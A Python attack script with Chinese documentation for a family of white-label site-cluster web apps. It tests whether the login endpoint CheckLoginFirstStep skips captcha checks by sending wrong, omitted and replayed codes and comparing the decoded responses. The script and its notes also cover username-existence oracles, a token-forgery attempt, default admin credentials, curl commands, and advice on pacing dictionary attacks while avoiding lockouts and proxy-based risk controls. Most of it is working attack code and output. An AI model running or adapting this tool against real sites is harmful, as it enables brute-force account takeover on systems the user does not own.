#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
白标站群登录门探针：/api/User/CheckLoginFirstStep 的图形验证码是否真的在服务端校验

【适用面 / 指纹】
  登录门   POST /api/User/CheckLoginFirstStep   (application/x-www-form-urlencoded)
  声明面   GET  /api/Api/GetVerifyCodeNew       → type.SceneUserLogin = 1/2 表示"需图形码"
  取图     GET  /api/User/GetAuthCode?rd=<rand>&guid=<32hex>  → PNG
  登录后   GetUserInfo / GetTransList / GetOrderList_New / GetAgentTeamMoney /
           TransferOperate / UpdPass / PostAgentUser / GetAccountNew
  该族响应体是编码的，固化配方 base64(reverse(str))（亦有 reverse(base64(str)) 变体）。
  必须先解码再比对，否则会把"同形"误判成"有差异"。reverse 是"按字符"而非按字节。

【判据：四个变体横向对照，两条同时成立才算绕过】
  A  code=0000（错码）       若校验生效 → 应返回"验证码错误/失效"类差异化文案
  B  完全省略 code 字段      若校验生效 → 应返回"验证码不能为空"类文案
  C  同一 guid 二次提交      若校验生效 → 应返回"验证码已使用/已过期"类文案
  D  不存在的用户名          用于确认是否附带用户名存在性 oracle
  成立条件：
    ① A/B/C/D 四者响应逐字节一致（比长度 + 比字节，不能只比肉眼）
    ② 解码后回显中不含任何验证码类字眼（验证码 / captcha / verify code / 图形）
  两条同时成立 ⇒ handler 内根本不存在图形码校验，登录门可做离线凭据强度验证。
  任一条不满足 ⇒ 结论不成立（已修复 / 换了文案 / 字段名不同）。

【常见失败原因】
  · 四个变体"看起来都不一样"  → 没解码就比对，先跑 decode_body()
  · 同一文案但正确口令也不放行 → 口令加密形态不对（AES/RSA 分段），先扒前端 bundle
  · 全返回 403 / 验证码回弹     → 真的在校验（或 WAF），本条不适用
  · 连接被重置 / 证书报错       → 别走代理；SNI 直接用 IP + 忽略证书校验

【重要限制】无图形码 ≠ 无限速。本条只证明验证码门失效；投字典前必须先用 20~30 条
低速请求确认有无 429 / 账号锁定 / 验证码回弹，再决定线程数与速率。

【本族已证否方向：前端 Token 伪造，别重走】
  该族前端从 localStorage 拼 JSON 塞进 Token 头（键名形如 USER_SESSION_KEY / LOGIN_USER_KEY，
  无签名无加密）。实测：14 变体 × 10 登录后接口 → 97/97 命中同一 152B 文案
  "温馨提示(NB139089):会话已过期，请重新登录！"；再补 28 组变体（Cookie / JSESSIONID /
  Authorization: Bearer / X-Token / 尾斜杠 / 双斜杠 / %2f）同样 152B 同形；
  GetAccountNew 对所有变体以及完全无 Token 恒返 4B "[]"。
  ⇒ 会话真值由 localStorage 的 ploginkey 键在服务端查照，鉴权逻辑不按变体分叉。
  换头名前先从前端 bundle grep localStorage 键名，别盲试 Authorization。

【原始回显（脱敏后，站点号已模糊）】
  GET /api/Api/GetVerifyCodeNew -> 200
    {"state":"success","message":"NB103367 开启验证码","data":"1",
     "type":{"SceneUserLogin":1,"SceneAgentPostUser":2,"SceneFindUserPwd":2,
             "SceneUserRegister":2,"SceneUsdtDraw":-1}}
  POST /api/User/CheckLoginFirstStep  A/B/C/D 四变体 -> 全部 200, 79B 逐字节相同
    {"state":"error","message":"温馨提示(NB129143):账号或者密码不正确！","data":null,"info":null}
  GET /api/User/GetAuthCode?rd=0.42&guid=<同一 guid> 两次 -> 200 PNG 3796B / 4932B
  Token 矩阵：10 接口 × 14 变体 -> 97/97 为 152B
    {"state":"error","message":"温馨提示(NB139089):会话已过期，请重新登录！"}

【手工 curl 版】该族响应体先解码再比对：
  curl -sk --noproxy '*' "https://T/api/Api/GetVerifyCodeNew"
  curl -sk --noproxy '*' -X POST "https://T/api/User/CheckLoginFirstStep" \
    -H 'Content-Type: application/x-www-form-urlencoded;charset=UTF-8' \
    --data 'username=admin&password=<md5>&code=0000&guid=<32hex>&jmptwo=1&usertype=&device_type=pc'
  # 再把 code 整段删掉重发、用同一个 guid 再发一次、换不存在用户名重发，四者比字节。

用法：
  python3 captcha_checkloginfirststep_probe.py https://<TARGET>:<PORT>
  python3 captcha_checkloginfirststep_probe.py https://<TARGET>:<PORT> --user admin --pass-hash <md5>
  python3 captcha_checkloginfirststep_probe.py https://<TARGET>:<PORT> --with-token-matrix

前置：无需任何账号/Cookie；脚本强制直连（不走代理），自签证书自动忽略。
"""
import argparse
import base64
import json
import ssl
import urllib.error
import urllib.request
import uuid

UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/124.0 Safari/537.36")

# 该族登录门返回"会话已过期"的固定文案特征（用于 Token 矩阵阴性判定）
SESSION_DEAD_MARK = "NB139089"
CAPTCHA_WORDS = ("验证码", "captcha", "verify code", "图形", "verification")


def decode_body(raw: bytes) -> str:
    """编解码嗅探。该族为 base64(reverse(字符串))，注意 reverse 是"按字符"而非按字节，
    故顺序必须是 b64decode -> utf8 -> [::-1]，不能对 bytes 取 [::-1]（会切碎多字节汉字）。
    兼容 reverse(base64(str)) 变体；都不成则原样返回。"""
    cands = []
    try:    # ① base64 -> utf8 -> 字符串反转
        cands.append(base64.b64decode(raw + b"=" * (-len(raw) % 4)).decode("utf-8")[::-1])
    except Exception:
        pass
    try:    # ② 先字符串反转 -> base64 -> utf8
        cands.append(base64.b64decode(raw.decode("utf-8")[::-1]
                                      + "=" * (-len(raw) % 4)).decode("utf-8"))
    except Exception:
        pass
    try:    # ③ 本来就是明文
        cands.append(raw.decode("utf-8"))
    except Exception:
        pass
    for txt in cands:
        if txt.strip().startswith(("{", "[")):
            return txt
    return raw.decode("utf-8", "replace")


def build_opener():
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    return urllib.request.build_opener(
        urllib.request.ProxyHandler({}),      # 直连：不少站群对代理出口另作风控
        urllib.request.HTTPSHandler(context=ctx),
    )


OPENER = build_opener()


def http(base, path, body=None, headers=None, timeout=15):
    url = base.rstrip("/") + path
    data = body.encode() if isinstance(body, str) else body
    req = urllib.request.Request(url, data=data, method="POST" if data is not None else "GET")
    req.add_header("User-Agent", UA)
    req.add_header("Accept", "application/json, text/plain, */*")
    if data is not None:
        req.add_header("Content-Type", "application/x-www-form-urlencoded;charset=UTF-8")
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    try:
        with OPENER.open(req, timeout=timeout) as r:
            return r.status, r.read(), dict(r.headers)
    except urllib.error.HTTPError as e:
        return e.code, e.read(), dict(e.headers)
    except Exception as e:                   # 连接层失败要显式报，别静默成"没差异"
        print("  [!] %s 请求失败: %s" % (path, e))
        return None, b"", {}


def login_body(user, pass_hash, code=None, guid=None,
               jmptwo="1", usertype="", device_type="pc"):
    """code=None 表示该字段整段省略（变体 B）；pass_hash 是该族前端 md5 后的密文。"""
    parts = ["username=%s" % user, "password=%s" % pass_hash]
    if code is not None:
        parts.append("code=%s" % code)
    parts += ["guid=%s" % (guid or uuid.uuid4().hex), "jmptwo=%s" % jmptwo,
              "usertype=%s" % usertype, "device_type=%s" % device_type]
    return "&".join(parts)


def show(label, status, raw):
    txt = decode_body(raw)
    print("[%s] HTTP %s raw=%dB decoded=%dB" % (label, status, len(raw), len(txt.encode("utf-8"))))
    print("    %s" % txt[:400])
    return status, raw, txt


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("base", help="如 https://1.2.3.4:2083")
    ap.add_argument("--user", default="admin")
    ap.add_argument("--pass-hash", default="e10adc3949ba59abbe56e057f20f883e")  # md5("123456")
    ap.add_argument("--with-token-matrix", action="store_true",
                    help="打印 Token 伪造阴性矩阵的复现要点（该族已证否）")
    a = ap.parse_args()
    base = a.base

    print("=" * 70)
    print("[0] 声明面：服务端自认登录场景开了图形码吗？")
    st, raw, _ = http(base, "/api/Api/GetVerifyCodeNew")
    _, _, txt = show("GetVerifyCodeNew", st, raw)
    try:
        j = json.loads(txt)
        scene = (j.get("type") or {}).get("SceneUserLogin")
        print("    SceneUserLogin=%s  -> 1/2 表示登录需要图形码，留作后面证伪的对照前提" % scene)
    except Exception:
        print("    [!] 未能解析，手工看回显")

    print("=" * 70)
    print("[1] 变体 A/B/C/D 横向对照（判据：是否出现验证码类差异化文案）")
    g = uuid.uuid4().hex
    results = []
    st, raw, _ = show("A 错码 code=0000",
                      *http(base, "/api/User/CheckLoginFirstStep",
                            login_body(a.user, a.pass_hash, "0000", g)))
    results.append(("A", st, raw))

    st, raw, _ = show("B 省略 code 字段",
                      *http(base, "/api/User/CheckLoginFirstStep",
                            login_body(a.user, a.pass_hash, None, g)))
    results.append(("B", st, raw))

    st, raw, _ = show("C 同 guid 重放 code=0000",
                      *http(base, "/api/User/CheckLoginFirstStep",
                            login_body(a.user, a.pass_hash, "0000", g)))
    results.append(("C", st, raw))

    st, raw, _ = show("D 不存在用户 username=zzq9x8v7",
                      *http(base, "/api/User/CheckLoginFirstStep",
                            login_body("zzq9x8v7", a.pass_hash, "0000", uuid.uuid4().hex)))
    results.append(("D", st, raw))

    print("-" * 70)
    print("[2] 判定")
    same = len(set(r for _, _, r in results)) == 1
    cap_hint = any(w.lower() in decode_body(r).lower()
                   for _, _, r in results for w in CAPTCHA_WORDS)
    print("    四变体响应逐字节一致: %s" % same)
    print("    回显中出现验证码类文案: %s" % cap_hint)
    if same and not cap_hint:
        print("    => 判定成立：handler 内不做图形码校验，登录门可做离线凭据强度验证。")
        print("       注意：无图形码 != 无限速，投字典前先用 20~30 条低速探 429/锁定。")
    else:
        print("    => 判定不成立或形态已变（可能已修复/换了文案），按回显人工复核。")

    print("=" * 70)
    print("[3] 旁证：图形码端点每次重放都出新图（guid 只是句柄，不绑定图片内容）")
    g2 = uuid.uuid4().hex
    for i in range(2):
        st, raw, _ = http(base, "/api/User/GetAuthCode?rd=0.42&guid=%s" % g2)
        print("    GET GetAuthCode #%d: HTTP %s %dB png=%s magic=%r"
              % (i + 1, st, len(raw), raw[:8] == b"\x89PNG\r\n\x1a\n", raw[:8]))

    if a.with_token_matrix:
        print("=" * 70)
        print("[4] Token 伪造阴性矩阵（该族已证否：会话真值在服务端，不在前端 Token）")
        print("    做法：10 个登录后接口 x 14 种 Token 变体（空/随机/伪造 JSON/URL 编码/截断/")
        print("          大小写/重复头等）全发一遍，比响应长度与字节。")
        print("    本族实测：97/97 命中 '%s' 的 152B 固定登录门文案；" % SESSION_DEAD_MARK)
        print("              再补 28 组 Cookie/JSESSIONID/Authorization:Bearer/X-Token 变体同样 152B；")
        print("              GetAccountNew 对所有变体及无 Token 恒返 4B '[]'。")
        print("    复用提示：换头名前先从前端 bundle grep localStorage 键名，别盲试 Authorization。")

    print("=" * 70)
    print("[失败排查] 同一文案但正确口令也不放行 -> 口令加密形态不对（前端 md5/AES/RSA 段），")
    print("           先扒 bundle 的加密函数再投字典；全返回 403/验证码 -> 真的在校验，本条不适用。")


if __name__ == "__main__":
    main()